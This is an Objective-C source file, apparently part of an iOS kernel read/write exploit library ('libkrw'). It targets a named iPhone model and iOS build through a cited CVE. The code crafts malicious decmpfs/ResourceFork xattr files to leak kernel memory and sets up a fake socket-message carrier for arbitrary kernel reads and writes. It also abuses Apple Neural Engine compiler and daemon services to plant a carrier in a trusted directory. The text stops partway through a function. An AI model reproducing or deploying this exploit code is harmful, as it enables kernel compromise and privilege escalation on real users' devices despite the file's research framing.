#include "LaraKRW_prefix.h"
// libkrw.m — self-contained on-device kernel R/W harness for iPhone17,5 / iOS 27.0 (24A435)
// AI-generated security research. Authorized owner device only; coordinated disclosure.
// All per-boot values (slide, C, task/proc, proc_ro/ucred/vm_map/pmap) are computed on device.

#import <Foundation/Foundation.h>
#include <CommonCrypto/CommonDigest.h>
#import <objc/message.h>
#import <objc/runtime.h>
#import <dlfcn.h>
#import <dispatch/dispatch.h>
#import <fcntl.h>
#import <pthread.h>
#import <signal.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <strings.h>
#import <unistd.h>
#import <dirent.h>
#import <errno.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <sys/mman.h>
#import <sys/time.h>
#import <sys/syscall.h>
#import <sys/socket.h>
#import <sys/sysctl.h>
#import <sys/xattr.h>
#import <compression.h>
#import <os/proc.h>
#import <time.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import "libkrw.h"
#include "lk_terminus_backend.h"
#include "lk_offsets.h"
#include "offsets_profile.h"

#ifndef SYS_getpid
#define SYS_getpid 20
#endif

#define KRW_CHUNK 65536
#define KRW_HOLE_OFF 16
#define KRW_LEAK_LEN (KRW_CHUNK - KRW_HOLE_OFF)
#define KRW_LEAK_NSHORT 16
#define KRW_LEAK_NFULL 16
#define KRW_LEAK_NREGIONS 16
#define KRW_LEAK_FILE_SIZE ((size_t)(KRW_LEAK_NSHORT + KRW_LEAK_NFULL) * KRW_CHUNK)

#define KRW_HEADER_MAGIC 0x0100000cfeedfacfULL
static uint64_t g_leak_lrs[16] = {0};

static krw_ctx_t gCtx;
static int gVerbose = 0;
static int gAutoUnload = 1;
static krw_progress_callback_t gProgressCb = NULL;

void krw_set_progress_callback(krw_progress_callback_t cb) { gProgressCb = cb; }

static void krw_progress(double p, const char *fmt, ...) __attribute__((format(printf, 2, 3)));
static void krw_progress(double p, const char *fmt, ...) {
    char status[192];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(status, sizeof(status), fmt, ap);
    va_end(ap);
    if (gProgressCb) gProgressCb(p, status);
}
static int gLoadCount = 0;
static char gDocsDir[PATH_MAX];
static char gTmpDir[PATH_MAX];
static char gLeakDir[PATH_MAX];
static char gFwPath[PATH_MAX];
static char gKwPath[PATH_MAX];

static NSMutableArray *gKeep = nil;
static id gLastModel = nil;
static id gLastExt = nil;
static id gOpModel = nil;
static id gOpExt = nil;
static id gBenignModel = nil;
static id gBenignExt = nil;
static id gDaemonConn = nil;
static Class gANEModel = Nil, gSandboxHelper = Nil, gANEDaemonConn = Nil;
static io_connect_t gConn = MACH_PORT_NULL;
static NSMutableData *gTpl21 = nil; // 21-op F2_LEAK template
static NSMutableData *gTpl23 = nil; // 23-op x20 kwrite template
static uint8_t *gLeakRsrc = NULL;
static size_t gLeakRsrcSize = 0;
static uint8_t *gLeakBuf = NULL;
static uint64_t gModelSeq = 0;
static uint64_t gLeakSeq = 0;
static uint16_t *gSlideCnt = NULL;
static uint32_t *gSlideMask = NULL;
static size_t gSlideCount = 0;
static int gInited = 0;
static int gTemplatesH15 = 0;
static int krw_load_template_family(NSString *family);
static uint64_t gPinAltSlides[8];
static int gPinAltCount = 0;

// ---- Terminus-style stable socket carrier (over F2 setup) ----
typedef struct {
    uint64_t next;
    uint64_t nextPacket;
    uint64_t data;
    int32_t length;
    uint16_t type;
    uint16_t flags;
    uint64_t extentData;
    uint64_t extentFree;
    uint32_t extentSize;
    uint32_t extentPadding;
    uint64_t extentArgument;
    uint64_t extentReference;
} krw_sock_msg_t;
static volatile int gKrwCancelRequested = 0;
static int gSockActive = 0;
static int gSockFaulted = 0;
static int gSockFDs[2] = {-1, -1};
static void *gSockPage = NULL;
static uint64_t gSockAlias = 0;
static uint64_t gSockSocket = 0;
static uint64_t gSockSavedQueue[6] = {0};
static uint64_t gSockReads = 0, gSockWrites = 0;
static void krw_always_log(const char *fmt, ...);
static int krw_socket_setup(void);
static void krw_socket_close(void);
static int krw_socket_read_buf(uint64_t addr, void *out, size_t len);
static int krw_socket_write_buf(uint64_t addr, const void *in, size_t len);
static int krw_socket_write_buf_exact(uint64_t addr, const void *in, size_t len);
static void krw_ksafe_note(uint64_t va);
static void krw_ksafe_reset(void);
static void krw_ksafe_add_range(uint64_t lo, uint64_t hi);
static int krw_ksafe_check(uint64_t va);
// Serializa TODAS las operaciones del socket-carrier (kread/kwrite por socket).
// El carrier comparte UN socketpair, UN msg falso (gSockPage+0x100) y UN sb_cc.
// Un kwrite hace un par de envios NO atomico (dato + "normalize" que baja sb_cc).
// Sin candado, el hilo de la UI (lee el pid) y el hilo del Apply se cruzaban a
// mitad de ese par -> el socket quedaba con sb_cc=8 sin mbuf -> panic sbflush /
// smalloc al cerrarse. Esto solo serializa; no cambia la logica del exploit.
static pthread_mutex_t gCarrierLock = PTHREAD_MUTEX_INITIALIZER;

static void krw_log(const char *fmt, ...) {
    if (!gVerbose) return;
    va_list ap; va_start(ap, fmt);
    vfprintf(stdout, fmt, ap); fprintf(stdout, "\n"); fflush(stdout);
    va_end(ap);
}

static double krw_now(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static uint32_t krw_rd32(const uint8_t *p) { uint32_t v; memcpy(&v,p,4); return v; }
static uint64_t krw_rd64(const uint8_t *p) { uint64_t v; memcpy(&v,p,8); return v; }

int krw_is_kptr(uint64_t v) {
    return lara_profile_is_kptr(v) ? 1 : 0;
}

static int krw_is_kernel_va(uint64_t v) {
    return lara_profile_is_kernel_va(v) ? 1 : 0;
}

static int gKrwMteCarrierOnly = 0;
static int gKrwMteDegraded = 0;

static int krw_sysctl_flag(const char *name) {
    int v = 0; size_t sz = sizeof(v);
    if (sysctlbyname(name, &v, &sz, NULL, 0) == 0) return v ? 1 : 0;
    return 0;
}

int krw_hw_mte_enabled(void) {
    // Runtime hardware capability detection (no machine/build string gate).
    return krw_sysctl_flag("hw.optional.arm.FEAT_MTE2") ||
           krw_sysctl_flag("hw.optional.arm.FEAT_MTE");
}

int krw_mte_carrier_only(void) { return gKrwMteCarrierOnly; }
int krw_mte_degraded_mode(void) { return gKrwMteDegraded; }

static uint64_t krw_pac39(uint64_t raw) {
    return lara_profile_preserve_ptr(raw);
}

static long krw_sys_getpid(void) { return syscall(SYS_getpid); }
static uint32_t krw_sys_getuid(void) { return (uint32_t)getuid(); }
static uint32_t krw_sys_geteuid(void) { return (uint32_t)geteuid(); }

// ---------------------------------------------------------------------------
// CVE-2026-132412 crafted decmpfs file helpers
// ---------------------------------------------------------------------------
typedef struct { int nshort, nfull; size_t table_size, rsrc_size, file_size; int nregions; } krw_layout_t;

static krw_layout_t krw_make_layout(int nshort, int nfull) {
    krw_layout_t L; memset(&L,0,sizeof(L));
    L.nshort=nshort; L.nfull=nfull; int n=nshort+nfull;
    L.table_size=(size_t)(n+1)*4;
    L.rsrc_size=L.table_size + (size_t)nshort*(1+KRW_HOLE_OFF) + (size_t)nfull*(1+KRW_CHUNK);
    L.file_size=(size_t)n*KRW_CHUNK;
    L.nregions = nshort <= nfull ? nshort : nfull;
    return L;
}

static uint8_t *krw_build_rsrc(const krw_layout_t *L) {
    uint8_t *r = malloc(L->rsrc_size); if (!r) return NULL;
    uint32_t *tab = (uint32_t *)r;
    tab[0]=(uint32_t)L->table_size;
    size_t off=L->table_size; int n=L->nshort+L->nfull;
    for (int i=0;i<n;i++) {
        int is_short=(i<L->nshort);
        size_t dlen=is_short?(1+KRW_HOLE_OFF):(1+KRW_CHUNK);
        size_t p=off; off+=dlen; tab[i+1]=(uint32_t)off;
        r[p]=0xCC;
        if (is_short) memset(r+p+1,0xAA,KRW_HOLE_OFF); else memset(r+p+1,0xBB,KRW_CHUNK);
    }
    return r;
}

static int krw_craft_file(const char *path) {
    char hdr[16]={'f','p','m','c',10,0,0,0};
    uint64_t usize=(uint64_t)KRW_LEAK_FILE_SIZE; memcpy(hdr+8,&usize,8);
    unlink(path);
    int fd=open(path,O_CREAT|O_TRUNC|O_RDWR,0644);
    if (fd<0) return -1;
    close(fd);
    errno=0; int s1=setxattr(path,"com.apple.decmpfs",hdr,16,0,XATTR_NOFOLLOW);
    errno=0; int s2=setxattr(path,"com.apple.ResourceFork",gLeakRsrc,gLeakRsrcSize,0,XATTR_NOFOLLOW);
    if (s1!=0 || s2!=0) {
        int ffd=open(path,O_RDWR);
        if (ffd>=0) {
            if (s1!=0) s1=fsetxattr(ffd,"com.apple.decmpfs",hdr,16,0,XATTR_NOFOLLOW);
            if (s2!=0) s2=fsetxattr(ffd,"com.apple.ResourceFork",gLeakRsrc,gLeakRsrcSize,0,XATTR_NOFOLLOW);
            close(ffd);
        }
    }
    errno=0; int cf=chflags(path,0x20);
    return (s1==0 && s2==0 && cf==0) ? 0 : -2;
}

// ---------------------------------------------------------------------------
// ANE model load (direct _ANEDaemonConnection XPC; no _ANEClient)
// ---------------------------------------------------------------------------
static int gConnRotations = 0;
static int gModelLoadsSinceSettle = 0;
// aned enforces a per-daemon-connection model-load budget (~125 loads) that
// is not drained by waiting; a fresh _ANEDaemonConnection resets it. Proactively
// rotate before the budget is reached and back off/rotate on refusal.
#define KRW_MODEL_PACE_LOADS 72
#define KRW_MODEL_PACE_USEC 100000
static id krw_new_daemon_conn(void) {
    id conn = nil;
    if (!gANEDaemonConn) return nil;
    SEL sConn = sel_registerName("daemonConnection");
    if ([gANEDaemonConn respondsToSelector:sConn]) {
        @try { conn = ((id(*)(id,SEL))objc_msgSend)((id)gANEDaemonConn, sConn); }
        @catch (NSException *e) { conn = nil; }
    }
    if (!conn) {
        SEL sConn2 = sel_registerName("userDaemonConnection");
        if ([gANEDaemonConn respondsToSelector:sConn2]) {
            @try { conn = ((id(*)(id,SEL))objc_msgSend)((id)gANEDaemonConn, sConn2); }
            @catch (NSException *e) { conn = nil; }
        }
    }
    return conn;
}
// ---------------------------------------------------------------------------
// H12/A13 compiler-clone transport (profile-driven: hwx_cpusubtype == 3).
// Adapted from Terminus transport.m (GPLv3; see LICENSE_Terminus.txt). The
// compiler service is used only to copy our carrier into aned's trusted clone
// directory; the carrier bytes are still patched entirely from the signed
// profile's ane_template fields.
// ---------------------------------------------------------------------------
static id gANEClient = nil;
static uint32_t gANEQoS = 21;
static int gUseCloneTransport = 0;
static int gCloneTransportAvailable = 0;
static char gCloneArch[8] = {0};
static char gCloneToken[8] = {0};

// Map the signed-profile ANE HWX subtype to the compiler target architecture.
// This is the same structural mapping used by the profile exporter
// (COMPILER_ARCH / clone_mlir_token), not a machine/build gate.
static int krw_clone_arch_for_subtype(uint32_t subtype, char *arch, size_t archCap,
                                      char *token, size_t tokenCap) {
    const char *a = NULL;
    switch (subtype) {
        case 1: a = "h11"; break;
        case 3: a = "h12"; break;
        case 4: a = "h13"; break;
        case 5: a = "h14"; break;
        case 6: a = "h15"; break;
        case 7: a = "h16"; break;
        case 9: a = "h17"; break;
        case 10: a = "h18"; break;
        case 11: a = "h18g"; break;
        default: return 0;
    }
    if (!arch || !token || archCap < 5 || tokenCap < 6) return 0;
    snprintf(arch, archCap, "%s", a);
    snprintf(token, tokenCap, "%s%s", a, (a[strlen(a) - 1] == 'g') ? "" : "g");
    return 1;
}

static NSString *const KRWCloneMLIRBase64 =
    @"TUzvUg1NTElSMjIuMC4wZ2l0AAEfBQMHBwMHHQUJAQkLDxMXA7OVEwOVDw8PDwsLCwsLjwuPCw/zCwsPCwsPCw8LCwsLCwsL"
    @"GwsLEwsLCwsLCwsLCwsTCwsLDwsLHwsPCwcTCxsLEzMLMwsLDzMLCwsLFwsDEw8jCw8HEw8PGwLGBREFABEBBR2PkREBAQUN"
    @"DQkFDwURBRMlC0EBAAAAAAAAAEAAAAAAAAAAAQAAAAAAAAABAAAAAAAAAAUVJQtBABAAAAAAAABAAAAAAAAAAEAAAAAAAAAA"
    @"AgAAAAAAAAAFFxEFAQM7HwEhIyUZJykrLS8BMQEzNTc5Oz0/GUFDRQdHAUkbSwFNAU8bUQFTAVUDV1lbA10HX2FjB2VnaWtt"
    @"AQUZBRsRAR0FHQUfEQ0BBSERAQ0FIwUlBScFKQUrAQEFLREB6PE5BgUvBTERB4ICBTMFNQU3BTkFOwU9BT8FQQVDBUURASID"
    @"BUcFSQVLEQEJBU0FTxEBEIDABkAFUREPAQVTHwMDc3UFVQMFd3mDhQVXAQV7fwMLCQsNAw99ERMVFwVZAwsJCw0DD4ERExUX"
    @"BVsFXQEDhwMLCQsNAw+JERMVFwVfDREFYQVjF5OqAwEFZQEKBBsJBQICBQUJAQkBBgQJGwMRBwEKAgECBAUFAwMDAwRVBQFR"
    @"bx0BBwRDAwEFA1EFcQMHBC0DBwsFBwUHBQAFBgUDAwUBAwcEBQMFBgMBBQEAKhVn8gMFKTcPNTUNER8vGTspMS1PVys3MzVL"
    @"Qz0fLy8pHQoCJS81QTMZNT8LEQ0LFxkPCQsPEQltcHMAYnVpbHRpbgBtb2R1bGUAZnVuYwBhZGQAcmV0dXJuAGVsZW1lbnRU"
    @"eXBlAGludGVybGVhdmUAbmFtZQBzaGFwZQBzdHJpZGVzAGgxNGcAbXBzLmFkZFVuaXF1ZUlkVG9NTElSTG9jYXRpb25zAG1w"
    @"cy5hbGxvd2VkQ29tcHV0ZURldmljZXMAbXBzLmFuZUFyY2gAbXBzLmFuZUJvbmRlZENvbXBpbGVNb2RlAG1wcy5hbmVDb21w"
    @"aWxlclNwYXRpYWxTcGxpdHRpbmcAbXBzLmFuZUVuYWJsZUZXVG9GV1NpZ25hbABtcHMuYW5lRW5hYmxlTGF0ZUxhdGNoAG1w"
    @"cy5hbmVSZWdpb25zU0hBADdERjY4ODIyMjk5Q0NFRTRBNDgxOUMyNDc0Njc3OEFBMUZENDA2MENBMUNBQkEwNkQ1M0I0MzAw"
    @"NzQyMjNCQTJfRTNCMEM0NDI5OEZDMUMxNDlBRkJGNEM4OTk2RkI5MjQyN0FFNDFFNDY0OUI5MzRDQTQ5NTk5MUI3ODUyQjg1"
    @"NQBtcHMuY2FsbGFibGVzAG1wcy5jb21waWxlck9wdGlvbnMAbXBzLmRldmljZUFyY2hpdGVjdHVyZQBtcHMuZGV2aWNlR1BV"
    @"Q29yZUNvdW50AG1wcy5kZXZpY2VUeXBlAG1wcy5lbmFibGVBTkVDSFdSYW5rUHJvbW90aW9uAG1wcy5lbmFibGVBTkVDVmFs"
    @"aWRhdGlvbldvcmtmbG93AG1wcy5lbmFibGVDb21waWxlUmVzb3VyY2VzRm9yUGFja2FnZQBtcHMuZW5hYmxlTUxJUkRpYWdu"
    @"b3N0aWNzAG1wcy5lbmFibGVQYXJhbGxlbEVuY29kZQBtcHMuZW5hYmxlU2hhcGVFcXVpdmFsZW5jZQBtcHMuaW5jbHVkZURl"
    @"YnVnSW5mbwBtcHMubWF4aW11bU51bWJlck9mUGFyYWxsZWxFbmNvZGluZ1JlZ2lvbnMAbXBzLm1pbmltdW1OdW1iZXJPZk9w"
    @"c0luUGFyYWxsZWxSZWdpb24AbXBzLm9wdGltaXphdGlvbkxldmVsAG1wcy5vcHRpbWl6YXRpb25Qcm9maWxlAG1wcy5wcmVm"
    @"ZXJyZWREZXZpY2UAbXBzLnJlZHVjZWRQcmVjaXNpb25GYXN0TWF0aABtcHMuc2RrSW5mbwBtcHMuc2hhcGVGdW5jdGlvbkNv"
    @"dW50AG1wcy51c2VBTkVMTElSAGlvX2luZm8AaW5wdXQAbWFpbl9BTkVfcmVnaW9uXzBfMF9fYXJnMABtYWluX0FORV9yZWdp"
    @"b25fMF8wX19hcmcxAG91dHB1dABtYWluX0FORV9yZWdpb25fMF8wX19vdXQ6MABtYWluX0FORV9yZWdpb25fMF8wAHoAKG1w"
    @"c0ZpbGVMb2MpOiAvQXBwbGVJbnRlcm5hbC9MaWJyYXJ5L0J1aWxkUm9vdHMvNH5DYXg0dWdDckhmMWtCODVGS2hvMXRZbDhh"
    @"UURiVmJHZ2pudmNUMmcvTGlicmFyeS9DYWNoZXMvY29tLmFwcGxlLnhicy9UZW1wb3JhcnlEaXJlY3RvcnkuSDZKN2cwL1Nv"
    @"dXJjZXMvTWV0YWxQZXJmb3JtYW5jZVNoYWRlcnNHcmFwaC9tcHNncmFwaC9NZXRhbFBlcmZvcm1hbmNlU2hhZGVyc0dyYXBo"
    @"L0NvcmUvRmlsZXMvTVBTR3JhcGhVdGlsaXRpZXMubW0ACBUFBQEBCwGLAY0B";

static NSData *krw_clone_mlir(int legacy) {
    static NSData *normal = nil;
    static NSData *legacyData = nil;
    static dispatch_once_t once;
    if (!gCloneToken[0]) return nil;
    dispatch_once(&once, ^{
        NSData *decoded = [[NSData alloc] initWithBase64EncodedString:KRWCloneMLIRBase64 options:0];
        NSMutableData *r = [decoded mutableCopy];
        NSData *oldArch = [@"h14g" dataUsingEncoding:NSASCIIStringEncoding];
        NSRange range = [r rangeOfData:oldArch options:0 range:NSMakeRange(0, r.length)];
        if (decoded.length == 1917 && range.location != NSNotFound) {
            const char *repl = gCloneToken;
            if (strlen(repl) == 4) {
                [r replaceBytesInRange:range withBytes:repl length:4];
                normal = [r copy];
                if (r.length > 0x1b && ((uint8_t *)r.mutableBytes)[0x1b] == 0x1d) {
                    ((uint8_t *)r.mutableBytes)[0x1b] = 0x1b;
                    legacyData = [r copy];
                }
            }
        }
    });
    return legacy ? (legacyData ?: normal) : normal;
}

static id krw_clone_safe_value(id object, NSString *key) {
    if (!object || key.length == 0) return nil;
    @try { return [object valueForKey:key]; }
    @catch (__unused NSException *e) { return nil; }
}

static BOOL krw_clone_hydrate_model(id model, NSDictionary *attributes,
                                  uint64_t programHandle,
                                  uint64_t intermediateHandle,
                                  char queueDepth, uint32_t numInputs,
                                  uint32_t numOutputs,
                                  NSString *cacheIdentifier) {
    Class controllerClass = objc_getClass("_ANEDeviceController");
    Class programClass = objc_getClass("_ANEProgramForEvaluation");
    Class mapperClass = objc_getClass("_ANEProgramIOSurfacesMapper");
    SEL updateSel = sel_registerName("updateModelAttributes:state:programHandle:intermediateBufferHandle:queueDepth:numInputs:numOutputs:");
    SEL controllerSel = sel_registerName("controllerWithProgramHandle:");
    SEL programSel = sel_registerName("programWithController:intermediateBufferHandle:queueDepth:");
    SEL mapperSel = sel_registerName("mapperWithController:");
    SEL setProgramSel = sel_registerName("setProgram:");
    SEL setMapperSel = sel_registerName("setMapper:");
    SEL setCacheSel = sel_registerName("setCacheURLIdentifier:");
    if (!controllerClass || !programClass || !mapperClass ||
        ![model respondsToSelector:updateSel] ||
        ![model respondsToSelector:setProgramSel] ||
        ![model respondsToSelector:setMapperSel]) {
        return NO;
    }
    void (*update)(id, SEL, id, uint64_t, uint64_t, uint64_t, char, uint32_t, uint32_t) =
        (void (*)(id, SEL, id, uint64_t, uint64_t, uint64_t, char, uint32_t, uint32_t))objc_msgSend;
    update(model, updateSel, attributes ?: @{}, 3, programHandle,
           intermediateHandle, queueDepth, numInputs, numOutputs);
    if ([model respondsToSelector:setCacheSel]) {
        ((void (*)(id, SEL, id))objc_msgSend)(model, setCacheSel, cacheIdentifier);
    }
    id controller = ((id (*)(id, SEL, uint64_t))objc_msgSend)(
        controllerClass, controllerSel, programHandle);
    id program = ((id (*)(id, SEL, id, uint64_t, char))objc_msgSend)(
        programClass, programSel, controller, intermediateHandle, queueDepth);
    id mapper = ((id (*)(id, SEL, id))objc_msgSend)(
        mapperClass, mapperSel, controller);
    if (!controller || !program || !mapper) return NO;
    ((void (*)(id, SEL, id))objc_msgSend)(model, setProgramSel, program);
    ((void (*)(id, SEL, id))objc_msgSend)(model, setMapperSel, mapper);
    return YES;
}

static uint64_t krw_clone_load_once(NSData *data, const char *tag, int legacy, id *outModel) {
    if (!data.length || !outModel) {
        krw_always_log("[libkrw] %s clone load skipped: data=%lu outModel=%p", tag,
                (unsigned long)(data.length), outModel);
        return 0;
    }
    if (!gANEClient) {
        krw_always_log("[libkrw] %s clone load skipped: gANEClient=nil", tag);
        return 0;
    }
    if (!gUseCloneTransport) {
        krw_always_log("[libkrw] %s clone load skipped: transport disabled", tag);
        return 0;
    }
    *outModel = nil;
    krw_always_log("[libkrw] %s clone attempt arch=%s token=%s legacy=%d data=%lu", tag,
            gCloneArch, gCloneToken, legacy, (unsigned long)data.length);
    NSString *uuid = NSUUID.UUID.UUIDString;
    NSFileManager *fm = NSFileManager.defaultManager;
    NSArray<NSString *> *supportDirs = NSSearchPathForDirectoriesInDomains(
        NSApplicationSupportDirectory, NSUserDomainMask, YES);
    NSString *modelDir = supportDirs.count
        ? [supportDirs.firstObject stringByAppendingPathComponent:@"krw-models"]
        : [NSString stringWithFormat:@"%s/krw-models", gDocsDir];
    NSError *err = nil;
    if (![fm createDirectoryAtPath:modelDir withIntermediateDirectories:YES attributes:nil error:&err]) {
        krw_always_log("[libkrw] %s h12 model dir mkdir failed: %s", tag, [[err description] UTF8String] ?: "?");
        return 0;
    }
    // Match the Terminus package layout: a .anepackage directory under
    // Application Support/krw-models. The compiler service preserves the
    // package directory name and copies the sibling carrier only for this
    // package layout.
    NSString *tagStr = [NSString stringWithUTF8String:tag ?: ""];
    NSString *safeTag = [[tagStr componentsSeparatedByCharactersInSet:
        [NSCharacterSet alphanumericCharacterSet].invertedSet]
        componentsJoinedByString:@"-"];
    NSString *packageName = [NSString stringWithFormat:@"%04llu-%@-%@.anepackage",
                             (unsigned long long)++gModelSeq, safeTag, uuid];
    NSString *packagePath = [modelDir stringByAppendingPathComponent:packageName];
    NSURL *packageURL = [NSURL fileURLWithPath:packagePath isDirectory:YES];
    if (![fm createDirectoryAtURL:packageURL withIntermediateDirectories:NO attributes:nil error:&err]) {
        krw_always_log("[libkrw] %s h12 package mkdir failed: %s", tag, [[err description] UTF8String] ?: "?");
        return 0;
    }
    NSString *archStr = [NSString stringWithUTF8String:gCloneArch];
    NSString *carrierName = [NSString stringWithFormat:@"carrier.%@.espresso.hwx",
                             [archStr uppercaseString]];
    NSString *constantsKey = [NSString stringWithFormat:@"krw-%@-clone-constants", archStr];
    NSDictionary *archOpts = @{ @"TargetArchitecture": archStr, @"UseExtendedMachoFormat": @YES };
    NSDictionary *compilerPlist = @{ @"all": archOpts, archStr: archOpts };
    NSData *compilerData = [NSPropertyListSerialization dataWithPropertyList:compilerPlist
        format:NSPropertyListXMLFormat_v1_0 options:0 error:&err];
    NSData *mlirData = krw_clone_mlir(legacy);
    NSURL *compilerURL = [packageURL URLByAppendingPathComponent:@"compiler_options.plist"];
    NSURL *mlirURL = [packageURL URLByAppendingPathComponent:@"main_ANE_region_0_0.bc.mlir"];
    NSURL *carrierURL = [packageURL URLByAppendingPathComponent:carrierName];
    BOOL ready = compilerData && mlirData &&
        [compilerData writeToURL:compilerURL options:NSDataWritingAtomic error:&err] &&
        [mlirData writeToURL:mlirURL options:NSDataWritingAtomic error:&err] &&
        [data writeToURL:carrierURL options:NSDataWritingAtomic error:&err];
    if (!ready) {
        krw_always_log("[libkrw] %s h12 package write failed: %s", tag, [[err description] UTF8String] ?: "?");
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    SEL modelWithConstants = sel_registerName("modelAtURL:key:mpsConstants:");
    if (![gANEModel respondsToSelector:modelWithConstants]) {
        krw_always_log("[libkrw] %s h12 _ANEModel lacks modelAtURL:key:mpsConstants:", tag);
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    NSString *compileKey = [NSString stringWithFormat:@"krw-%@-clone-compile-%@", archStr, uuid];
    id compileModel = ((id (*)(id, SEL, id, id, id))objc_msgSend)(
        (id)gANEModel, modelWithConstants, packageURL, compileKey, constantsKey);
    if (!compileModel) {
        krw_always_log("[libkrw] %s h12 compile model create failed", tag);
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    NSDictionary *compileOpts = @{
        @"kANEFModelType": @"kANEFModelANECIR",
        @"kANEFCompilerOptionsFilenameKey": @"compiler_options.plist",
        @"kANEFNetPlistFilenameKey": @"main_ANE_region_0_0.bc.mlir",
        @"kANEFTargetArchitectureKey": archStr,
        @"kANEFRetainModelsWithoutSourceURLKey": @YES,
    };
    SEL compileSel = sel_registerName("compileModel:options:qos:error:");
    NSError *compileErr = nil;
    BOOL compiled = NO;
    @try {
        compiled = ((BOOL (*)(id, SEL, id, NSDictionary *, unsigned int, NSError **))objc_msgSend)(
            gANEClient, compileSel, compileModel, compileOpts, gANEQoS, &compileErr);
    } @catch (NSException *e) {
        krw_always_log("[libkrw] %s h12 compile exception: %s", tag, e.reason.UTF8String ?: "?");
    }
    NSDictionary *attrs = krw_clone_safe_value(compileModel, @"modelAttributes");
    id inputObj = [attrs isKindOfClass:NSDictionary.class] ? attrs[@"CompiledInputSourceFileName"] : nil;
    NSString *compiledInput = [inputObj isKindOfClass:NSURL.class] ? [(NSURL *)inputObj path] :
        ([inputObj isKindOfClass:NSString.class] ? (NSString *)inputObj : nil);
    krw_always_log("[libkrw] %s clone compile arch=%s token=%s carrier=%s legacy=%d ok=%d input=%s err=%s", tag,
            gCloneArch, gCloneToken, carrierName.UTF8String ?: "?",
            legacy, compiled ? 1 : 0, compiledInput.UTF8String ?: "<nil>",
            [[compileErr description] UTF8String] ?: "none");
    if (!compiled || compiledInput.length == 0) {
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    NSString *cloneDir = [compiledInput stringByDeletingLastPathComponent];
    NSString *clonedCarrierPath = [cloneDir stringByAppendingPathComponent:carrierName];
    // The clone directory is owned by the ANE compiler service outside the app
    // container; a direct fileExistsAtPath probe can be sandbox-denied even
    // when the carrier is present. Match Terminus and hand the URL straight to
    // _ANEModel; aned resolves it. Keep a diagnostic-only probe.
    BOOL clonedCarrierSeen = [fm fileExistsAtPath:clonedCarrierPath];
    if (!clonedCarrierSeen) {
        NSArray *contents = [fm contentsOfDirectoryAtPath:cloneDir error:nil];
        krw_always_log("[libkrw] %s h12 cloned carrier probe unseen at %s cloneDir=%s contents=%s (continuing)",
                tag, clonedCarrierPath.UTF8String ?: "?",
                cloneDir.UTF8String ?: "?",
                [[contents description] UTF8String] ?: "?");
    }
    NSURL *clonedURL = [NSURL fileURLWithPath:clonedCarrierPath isDirectory:NO];
    NSString *loadKey = [NSString stringWithFormat:@"krw-%@-clone-load-%@", archStr, uuid];
    id model = ((id (*)(id, SEL, id, id, id))objc_msgSend)(
        (id)gANEModel, modelWithConstants, clonedURL, loadKey, constantsKey);
    if (!model) {
        krw_always_log("[libkrw] %s h12 cloned model create failed", tag);
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    NSDictionary *opts = @{ @"kANEFModelType": @"kANEFModelPreCompiled",
                            @"kANEFPerformanceStatsMask": @2 };
    SEL connSel = sel_registerName("connectionForLoadingModel:options:");
    id loadConn = nil;
    @try {
        loadConn = ((id (*)(id, SEL, id, id))objc_msgSend)(gANEClient, connSel, model, opts);
    } @catch (NSException *e) {
        krw_always_log("[libkrw] %s h12 connection exception: %s", tag, e.reason.UTF8String ?: "?");
    }
    if (!loadConn) {
        krw_always_log("[libkrw] %s h12 no load connection", tag);
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    SEL loadSel = sel_registerName("loadModel:sandboxExtension:options:qos:withReply:");
    if (![loadConn respondsToSelector:loadSel]) {
        krw_always_log("[libkrw] %s h12 load connection lacks load selector", tag);
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    __block BOOL success = NO, hydrated = NO;
    __block NSError *replyErr = nil;
    __block uint64_t ph = 0;
    __block uint32_t nin = 0, nout = 0;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    void (^reply)(BOOL, NSDictionary *, uint64_t, uint64_t, char, unsigned int, unsigned int, NSString *, NSError *) =
        ^(BOOL ok, NSDictionary *attributes, uint64_t handle, uint64_t intermediateHandle,
          char queueDepth, unsigned int inputs, unsigned int outputs,
          NSString *cacheIdentifier, NSError *error) {
            success = ok; replyErr = error; ph = handle; nin = inputs; nout = outputs;
            if (ok) {
                hydrated = krw_clone_hydrate_model(model, attributes, handle, intermediateHandle,
                                                 queueDepth, inputs, outputs, cacheIdentifier);
            }
            dispatch_semaphore_signal(sem);
        };
    @try {
        ((void (*)(id, SEL, id, id, NSDictionary *, unsigned int, id))objc_msgSend)(
            loadConn, loadSel, model, nil, opts, gANEQoS, reply);
    } @catch (NSException *e) {
        krw_always_log("[libkrw] %s h12 load exception: %s", tag, e.reason.UTF8String ?: "?");
        [fm removeItemAtPath:packagePath error:nil];
        return 0;
    }
    long w = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)60 * NSEC_PER_SEC));
    [fm removeItemAtPath:packagePath error:nil];
    if (w != 0 || !success || !ph || !hydrated) {
        krw_always_log("[libkrw] %s h12 clone load failed legacy=%d w=%ld ok=%d ph=0x%llx hydrated=%d err=%s",
                tag, legacy, w, success ? 1 : 0, (unsigned long long)ph,
                hydrated ? 1 : 0, [[replyErr description] UTF8String] ?: "none");
        return 0;
    }
    krw_always_log("[libkrw] %s clone load ok arch=%s token=%s legacy=%d ph=0x%llx in=%u out=%u",
            tag, gCloneArch, gCloneToken, legacy,
            (unsigned long long)ph, nin, nout);
    *outModel = model;
    return ph;
}

static uint64_t krw_load_model_path_clone(const char *path, const char *tag, int keepInGKeep) {
    NSData *data = [NSData dataWithContentsOfFile:[NSString stringWithUTF8String:path]];
    if (!data.length) return 0;
    static const useconds_t backoff_us[4] = { 0, 350000, 900000, 1700000 };
    uint64_t ph = 0;
    id model = nil;
    for (int attempt = 0; attempt < 4; attempt++) {
        if (attempt > 0) usleep(backoff_us[attempt]);
